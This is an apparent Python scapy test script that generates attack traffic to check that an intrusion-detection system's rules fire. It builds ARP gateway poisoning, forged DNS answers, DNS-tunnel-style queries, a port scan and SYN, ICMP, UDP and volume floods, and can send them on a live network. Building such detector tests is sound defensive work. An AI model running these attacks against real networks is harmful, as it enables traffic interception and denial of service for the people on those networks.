#!/usr/bin/env python3
"""Active 802.3/IP stimulus kit: one bounded attack per rule in rules.py.

Each mode emits exactly the signature its rule matches, so a run proves the
detector fires. Targets are resolved from the live routing table; nothing is
hardcoded. Raw sockets need CAP_NET_RAW, so run under sudo.

    sudo ./attack.py arp_poison        # ARP-01 + ARP-03
    sudo ./attack.py --offline all     # write pcap, send nothing
"""
from __future__ import annotations

import argparse
import os
import random
import socket
import string
import struct
import sys
import time
from pathlib import Path

from scapy.all import (ARP, DNS, DNSQR, DNSRR, Ether, ICMP, IP, TCP, UDP,
                       conf, get_if_hwaddr, getmacbyip, sendp, wrpcap)

WIDTH = 10.0          # must mirror the IDS window; pacing keeps each burst inside one
SUBNET_MAC = "02:00:00:00:00:01"
BSRC_MAC = "02:00:00:00:00:02"


class Target:
    def __init__(self, iface=None, gateway=None, local=None, resolver=None):
        default = conf.route.route("0.0.0.0")
        self.iface = iface or default[0]
        self.local = local or default[1]
        self.gateway = gateway or default[2]
        self.mac = get_if_hwaddr(self.iface)
        self.resolver = resolver or self._resolver() or self.gateway
        self.net = self.local.rsplit(".", 1)[0]

    @staticmethod
    def _resolver():
        try:
            for line in Path("/etc/resolv.conf").read_text().splitlines():
                if line.startswith("nameserver"):
                    return line.split()[1]
        except OSError:
            pass
        return None

    def gateway_mac(self):
        try:
            found = getmacbyip(self.gateway)
        except OSError:
            found = None
        return found or "ff:ff:ff:ff:ff:ff"

    def report(self):
        print(f"interface {self.iface}  local {self.local}  gateway {self.gateway}  resolver {self.resolver}")
        print(f"local mac {self.mac}  subnet {self.net}.0/24")


DELIVERY = "shadow"   # shadow: unknown unicast MAC, captured on TX, no peer answers
DEAD_MAC = "02:00:00:00:00:fe"


def l2(t: Target, payload, dst=None):
    dest = dst or (t.gateway_mac() if DELIVERY == "real" else DEAD_MAC)
    return Ether(src=t.mac, dst=dest) / payload


def run(items, t: Target, offline: Path | None):
    """items is a list of (delay_seconds, packet). Offline writes a pcap instead."""
    if offline is not None:
        base = time.time()
        for delay, packet in items:
            packet.time = base + delay
        wrpcap(str(offline), [p for _, p in items])
        print(f"wrote {len(items)} frames -> {offline}")
        return
    started = time.monotonic()
    index = 0
    while index < len(items):
        # Coalesce everything scheduled within the next 50 ms into one sendp call:
        # per-packet Python overhead cannot sustain a 1 kB/0.8 ms burst otherwise.
        horizon = items[index][0] + 0.05
        chunk = []
        while index < len(items) and items[index][0] <= horizon:
            chunk.append(items[index])
            index += 1
        remaining = started + chunk[0][0] - time.monotonic()
        if remaining > 0:
            time.sleep(remaining)
        if len(chunk) == 1:
            sendp(chunk[0][1], iface=t.iface, verbose=0)
        else:
            sendp([packet for _, packet in chunk], iface=t.iface, verbose=0)
    print(f"sent {len(items)} frames on {t.iface}")


def arp_poison(t: Target, count: int):
    """ARP-01: same gateway IP announced under alternating MACs. ARP-03 rides along.

    Every frame is gratuitous (psrc == pdst == gateway), so 16 frames clear the
    gratuitous-ARP threshold as well as the IP-MAC change threshold.
    """
    claim = [t.mac, SUBNET_MAC, t.mac, SUBNET_MAC, t.mac, SUBNET_MAC]
    items = []
    for i in range(count):
        mac = claim[i % len(claim)]
        arp = ARP(op=2, hwsrc=mac, psrc=t.gateway, hwdst="00:00:00:00:00:00", pdst=t.gateway)
        items.append((i * 0.15, Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") / arp))
    return items


def arp_restore(t: Target):
    """Undo the poison: re-announce the gateway's real MAC."""
    mac = t.gateway_mac()
    return [(0.0, Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
             ARP(op=2, hwsrc=mac, psrc=t.gateway, hwdst="ff:ff:ff:ff:ff:ff", pdst=t.gateway))]


def arp_replies(t: Target, count: int):
    """ARP-02: repl(ies) nobody asked for, source MAC not matching eth.src."""
    holder = f"{t.net}.250"
    items = []
    for i in range(count):
        arp = ARP(op=2, hwsrc=SUBNET_MAC, psrc=holder, hwdst="ff:ff:ff:ff:ff:ff", pdst=t.local)
        items.append((i * 0.1, Ether(src=BSRC_MAC, dst="ff:ff:ff:ff:ff:ff") / arp))
    return items


def gratuitous(t: Target, count: int):
    """ARP-03: repeated self-announcement, one MAC, so only the rate rule trips."""
    items = []
    for i in range(count):
        arp = ARP(op=2, hwsrc=SUBNET_MAC, psrc=f"{t.net}.250",
                  hwdst="00:00:00:00:00:00", pdst=f"{t.net}.250")
        items.append((i * 0.1, Ether(src=SUBNET_MAC, dst="ff:ff:ff:ff:ff:ff") / arp))
    return items


def syn_flood(t: Target, count: int):
    """TCP-01: distinct source ports, SYN only, never completes."""
    items = []
    span = min(WIDTH - 1, count * 0.02)
    for i in range(count):
        packet = IP(src=t.local, dst=t.gateway) / TCP(sport=20000 + i, dport=80, flags="S",
                                                      seq=random.getrandbits(32))
        items.append((i * span / count, l2(t, packet)))
    return items


def port_scan(t: Target, count: int):
    """TCP-02: SYN across many destination ports from one source."""
    items = []
    for i in range(count):
        packet = IP(src=t.local, dst=t.gateway) / TCP(sport=40000 + i, dport=1 + i * 3,
                                                      flags="S", seq=random.getrandbits(32))
        items.append((i * 0.05, l2(t, packet)))
    return items


def rst_flood(t: Target, count: int):
    """TCP-03: RST volume from one source."""
    items = []
    for i in range(count):
        packet = IP(src=t.local, dst=t.gateway) / TCP(sport=30000 + i, dport=80, flags="R",
                                                      seq=random.getrandbits(32))
        items.append((i * 0.03, l2(t, packet)))
    return items


def icmp_flood(t: Target, count: int):
    """IP-01: echo requests to a single destination."""
    items = []
    span = min(WIDTH - 1, count * 0.006)
    for i in range(count):
        items.append((i * span / count, l2(t, IP(src=t.local, dst=t.gateway) / ICMP(type=8, id=i & 0xffff,
                                                                                  seq=i & 0xffff))))
    return items


def udp_flood(t: Target, count: int):
    """IP-02: UDP concentration on one destination port."""
    items = []
    span = min(WIDTH - 1, count * 0.002)
    for i in range(count):
        items.append((i * span / count, l2(t, IP(src=t.local, dst=t.gateway) /
                                           UDP(sport=50000 + (i % 1000), dport=9) / struct.pack("!I", i))))
    return items


def dns_flood(t: Target, count: int):
    """DNS-03: query volume at one resolver, ordinary names only."""
    items = []
    span = min(WIDTH - 1, count * 0.01)
    for i in range(count):
        name = f"host{i}.probe.test"
        query = IP(src=t.local, dst=t.resolver) / UDP(sport=41000 + i, dport=53) / DNS(id=i & 0xffff,
                rd=1, qd=DNSQR(qname=name))
        items.append((i * span / count, l2(t, query)))
    return items


def dns_tunnel(t: Target, count: int):
    """DNS-02: unique 40-char labels under one suffix, high entropy, one client."""
    items = []
    alphabet = string.ascii_lowercase
    span = min(WIDTH - 1, count * 0.02)
    for i in range(count):
        label = "".join(random.choice(alphabet) for _ in range(40))
        name = f"{label}.exfil.test"
        query = IP(src=t.local, dst=t.resolver) / UDP(sport=42000 + i, dport=53) / DNS(id=i & 0xffff,
                rd=1, qd=DNSQR(qname=name))
        items.append((i * span / count, l2(t, query)))
    return items


def dns_spoof(t: Target, count: int):
    """DNS-01: unsolicited answers from the resolver that match no query record."""
    items = []
    for i in range(count):
        name = f"forged{i}.test"
        response = (IP(src=t.resolver, dst=t.local) / UDP(sport=53, dport=43000 + i) /
                    DNS(id=random.getrandbits(16), qr=1, aa=1, rd=1, ra=1,
                        qd=DNSQR(qname=name), an=DNSRR(rrname=name, type="A", ttl=60,
                                                      rdata=f"10.0.0.{i + 1}")))
        items.append((i * 0.1, l2(t, response)))
    return items


def volume(t: Target):
    """IP-03: two baseline windows, then a burst over 10 MB from one source."""
    items, t0 = [], 0.0
    for _phase in range(2):
        for i in range(200):
            # Rotate the destination port so the volume burst does not also trip IP-02.
            items.append((t0 + i * 0.05, l2(t, IP(src=t.local, dst=t.gateway) /
                                            UDP(sport=33000 + (i % 400), dport=20000 + (i % 400)) / os.urandom(1000))))
        t0 += WIDTH + 0.5
    for i in range(11000):
        items.append((t0 + i * 0.0008, l2(t, IP(src=t.local, dst=t.gateway) /
                                          UDP(sport=33000 + (i % 400), dport=20000 + (i % 400)) / os.urandom(1000))))
    return items


def proto_shift(t: Target):
    """IP-04: two TCP-baseline windows, then a UDP-dominated window."""
    items, t0 = [], 0.0
    for _phase in range(2):
        for i in range(150):
            items.append((t0 + i * 0.05, l2(t, IP(src=t.local, dst=t.gateway) /
                                            TCP(sport=45000 + i, dport=80, flags="A"))))
        t0 += WIDTH + 0.5
    for i in range(150):
        items.append((t0 + i * 0.05, l2(t, IP(src=t.local, dst=t.gateway) /
                                        UDP(sport=46000 + i, dport=53) / (b"x" * 40))))
    return items


ATTACKS = {
    "arp_poison":   (arp_poison,   16, "ARP-01,ARP-03"),
    "arp_restore":  (arp_restore,  1,  ""),
    "arp_replies":  (arp_replies,  40, "ARP-02"),
    "gratuitous":   (gratuitous,   16, "ARP-03"),
    "syn_flood":    (syn_flood,    150, "TCP-01"),
    "port_scan":    (port_scan,    40, "TCP-02"),
    "rst_flood":    (rst_flood,    60, "TCP-03"),
    "icmp_flood":   (icmp_flood,   320, "IP-01"),
    "udp_flood":    (udp_flood,    1050, "IP-02"),
    "dns_flood":    (dns_flood,    210, "DNS-03"),
    "dns_tunnel":   (dns_tunnel,   40, "DNS-02"),
    "dns_spoof":    (dns_spoof,    10, "DNS-01"),
    "volume":       (volume,       1,  "IP-03"),
    "proto_shift":  (proto_shift,  1,  "IP-04"),
}


def main(argv) -> int:
    parser = argparse.ArgumentParser(description="Bounded attack stimulus for the WiFi IDS rules.")
    parser.add_argument("attack", choices=sorted(ATTACKS) + ["all"])
    parser.add_argument("--count", type=int, default=None)
    parser.add_argument("--iface")
    parser.add_argument("--gateway")
    parser.add_argument("--local")
    parser.add_argument("--resolver")
    parser.add_argument("--offline", type=Path, help="write pcap here instead of transmitting")
    parser.add_argument("--deliver", choices=("shadow", "real"), default="shadow",
                        help="shadow (default) sends to an unused MAC so nothing replies; "
                             "real addresses the gateway MAC and hits the network")
    args = parser.parse_args(argv)

    global DELIVERY
    DELIVERY = args.deliver
    target = Target(args.iface, args.gateway, args.local, args.resolver)
    target.report()

    selected = [args.attack] if args.attack != "all" else [n for n in ATTACKS if n != "arp_restore"]
    for name in selected:
        factory, default, expect = ATTACKS[name]
        count = args.count if args.count is not None else default
        items = factory(target) if default == 1 else factory(target, count)
        for delay, packet in items:
            packet.time = time.time() + delay
        path = None
        if args.offline is not None:
            path = args.offline if len(selected) == 1 else args.offline.with_name(
                f"{args.offline.stem}-{name}{args.offline.suffix}")
        print(f"[{name}] expect {expect or 'no rule'}")
        run(items, target, path)

    if args.offline is None and args.attack in ("arp_poison", "all"):
        print("restoring gateway mapping in 3s; connectivity returns when the router re-ARPs")
        time.sleep(3)
        run(arp_restore(target), target, None)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
